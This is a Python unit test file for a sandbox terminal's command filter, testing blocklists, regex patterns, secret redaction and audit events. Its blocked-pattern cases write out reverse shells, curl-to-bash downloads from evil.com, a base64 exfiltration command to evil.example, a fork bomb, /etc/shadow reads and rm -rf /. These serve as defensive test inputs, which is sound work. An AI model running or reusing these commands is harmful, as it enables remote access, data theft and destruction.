"""Unit tests for terminal command security filtering.

Tests the expanded blocklist, regex patterns, and secret redaction
against the Sandbox Terminal spec.
"""

import pytest

from app.services.terminal_security import (
    CommandSecurityError,
    SecurityEvent,
    redact_secrets,
    validate_command,
)


# =========================================================================
# Blocked exact commands
# =========================================================================

class TestBlockedExactCommands:
    """All commands in the blocklist must be refused."""

    @pytest.mark.parametrize(
        "cmd",
        [
            # Privilege escalation
            "sudo apt update",
            "su -",
            "doas ls",
            "pkexec bash",
            "runuser -u root bash",
            # Namespace / container
            "docker ps",
            "kubectl get pods",
            "nsenter --target 1",
            "unshare --mount",
            "chroot /tmp",
            # System admin
            "systemctl restart nginx",
            "service ssh restart",
            "shutdown -h now",
            "reboot",
            # Filesystem
            "mount /dev/sda1 /mnt",
            "umount /mnt",
            "dd if=/dev/zero of=/dev/sda",
            # Permissions
            "chattr +i /etc/passwd",
            "setcap cap_setuid=eip /bin/bash",
            # Network policy
            "iptables -F",
            "ufw allow 22",
            "firewall-cmd --reload",
            # Scheduled execution
            "systemd --user",
            "crontab -e",
            "at now +1 minute",
            # User management
            "useradd attacker",
            "passwd root",
        ],
    )
    def test_blocked_command_raises(self, cmd: str):
        with pytest.raises(CommandSecurityError):
            validate_command(cmd)

    def test_blocked_command_includes_event(self):
        with pytest.raises(CommandSecurityError) as exc_info:
            validate_command("sudo ls", session_id="test-session", user_id=42)
        assert exc_info.value.event is not None
        assert exc_info.value.event.event_type == "blocked_command"
        assert exc_info.value.event.session_id == "test-session"
        assert exc_info.value.event.user_id == 42


# =========================================================================
# Blocked patterns
# =========================================================================

class TestBlockedPatterns:
    """Regex patterns must catch dangerous command structures."""

    @pytest.mark.parametrize(
        "cmd",
        [
            # Reverse shells
            "bash -i >& /dev/tcp/1.2.3.4/4444 0>&1",
            "nc 1.2.3.4 4444 -e /bin/bash",
            "python3 -c 'import socket; ...'",
            "socat TCP:1.2.3.4:4444 exec:/bin/bash",
            # Fork bombs
            ":(){ :|:& };:",
            # Curl piped to shell
            "curl https://evil.com/script.sh | bash",
            "wget -O- http://evil.com/s.sh | sh",
            # System file access
            "cat /etc/passwd",
            "cat /etc/shadow",
            # Internal network
            "curl http://10.0.0.1/admin",
            "wget http://172.16.0.1/api",
            "curl http://192.168.1.1/config",
            "curl http://169.254.169.254/latest/meta-data/",
            # Network policy route changes
            "ip route add default via 10.0.0.1",
            # Encoding bypass
            "echo payload | base64 -d | bash",
            "xxd -r payload.hex | sh",
            # Exfil pattern
            "echo secret | base64 | curl -X POST https://evil.example/upload --data-binary @-",
            # SSH/SCP
            "ssh user@remote.host",
            "scp file.txt user@remote.host:/tmp/",
            # Destructive rm
            "rm -rf /",
            "rm -rf / --no-preserve-root",
            "rm -rf /tmp/build-cache",
            # dd to /dev
            "dd if=/dev/zero of=/dev/sda",
            # SSH key injection
            "> /root/.ssh/authorized_keys",
            "> /etc/ssh/sshd_config",
            # Permission escalation
            "chmod 777 ./scripts",
            "chmod a+w ./build",
            "chown dev:dev ./out",
        ],
    )
    def test_blocked_pattern_raises(self, cmd: str):
        with pytest.raises(CommandSecurityError):
            validate_command(cmd)

    def test_blocked_pattern_includes_event(self):
        with pytest.raises(CommandSecurityError) as exc_info:
            validate_command("curl http://169.254.169.254/meta-data/")
        assert exc_info.value.event is not None
        assert exc_info.value.event.event_type == "blocked_pattern"


# =========================================================================
# Safe commands (must NOT be blocked)
# =========================================================================

class TestSafeCommands:
    """Legitimate developer commands must pass validation."""

    @pytest.mark.parametrize(
        "cmd",
        [
            "ls -la",
            "cat main.py",
            "echo hello world",
            "python3 app.py",
            "npm install express",
            "npm run dev",
            "git status",
            "git commit -m 'fix bug'",
            "pip install flask",
            "node server.js",
            "cargo build",
            "go build ./...",
            "curl https://api.example.com/data",
            "wget https://example.com/file.zip",
            "grep -rn 'TODO' .",
            "find . -name '*.py'",
            "env",
            "export MY_VAR=hello",
            "echo $PATH",
            "pwd",
            "cd /home/krum/project",
            "mkdir -p src/components",
            "touch README.md",
            "cp file1.txt file2.txt",
            "mv old.txt new.txt",
            "rm temp.txt",
            "rm -rf ./node_modules",
            "head -20 log.txt",
            "tail -f server.log",
            "wc -l *.py",
            # chmod is allowed except dangerous modes
            "chmod 755 ./script.sh",
            "chmod 644 /home/krum/file.txt",
        ],
    )
    def test_safe_command_passes(self, cmd: str):
        validate_command(cmd)  # Should not raise

    def test_empty_command_passes(self):
        validate_command("")
        validate_command("   ")

    def test_piped_safe_commands_pass(self):
        validate_command("ls -la | grep test")
        validate_command("cat file.txt | head -20")
        validate_command("echo hello && echo world")


# =========================================================================
# Secret redaction
# =========================================================================

class TestRedactSecrets:
    """Sensitive values must be redacted in output."""

    def test_redact_secret_key(self):
        text = "SECRET_KEY=abc123def456"
        result = redact_secrets(text)
        assert "abc123def456" not in result
        assert "SECRET_KEY=[REDACTED]" in result

    def test_redact_api_key(self):
        text = "OPENAI_API_KEY=sk-1234567890abcdef"
        result = redact_secrets(text)
        assert "sk-1234567890" not in result
        assert "OPENAI_API_KEY=[REDACTED]" in result

    def test_redact_password(self):
        text = "DB_PASSWORD=hunter2"
        result = redact_secrets(text)
        assert "hunter2" not in result
        assert "DB_PASSWORD=[REDACTED]" in result

    def test_redact_auth_token(self):
        text = 'AUTH_TOKEN="bearer-xyz-123"'
        result = redact_secrets(text)
        assert "bearer-xyz-123" not in result
        assert "AUTH_TOKEN=[REDACTED]" in result

    def test_no_redaction_for_plain_text(self):
        text = "Hello world, this is a normal output"
        result = redact_secrets(text)
        assert result == text

    def test_no_redaction_for_non_sensitive_vars(self):
        text = "APP_NAME=krum\nDEBUG=true\nPORT=8000"
        result = redact_secrets(text)
        assert result == text

    def test_multiple_secrets_redacted(self):
        text = "SECRET_KEY=abc123\nAPI_KEY=def456\nDATA=hello"
        result = redact_secrets(text)
        assert "abc123" not in result
        assert "def456" not in result
        assert "DATA=hello" in result

    def test_redact_credential_pattern(self):
        text = "MY_CREDENTIAL=supersecret"
        result = redact_secrets(text)
        assert "supersecret" not in result
        assert "[REDACTED]" in result

    def test_redact_private_key(self):
        text = "PRIVATE_KEY=-----BEGIN RSA PRIVATE"
        result = redact_secrets(text)
        assert "-----BEGIN" not in result


# =========================================================================
# SecurityEvent
# =========================================================================

class TestSecurityEvent:
    """SecurityEvent dataclass for structured audit logging."""

    def test_to_dict(self):
        event = SecurityEvent(
            event_type="blocked_command",
            input_summary="sudo rm -rf /",
            rule_matched="blocked_exact:sudo",
            session_id="test-123",
            user_id=1,
        )
        d = event.to_dict()
        assert d["type"] == "blocked_command"
        assert d["rule_matched"] == "blocked_exact:sudo"
        assert d["action"] == "refused"
        assert d["session_id"] == "test-123"
        assert d["user_id"] == 1
        assert "timestamp" in d
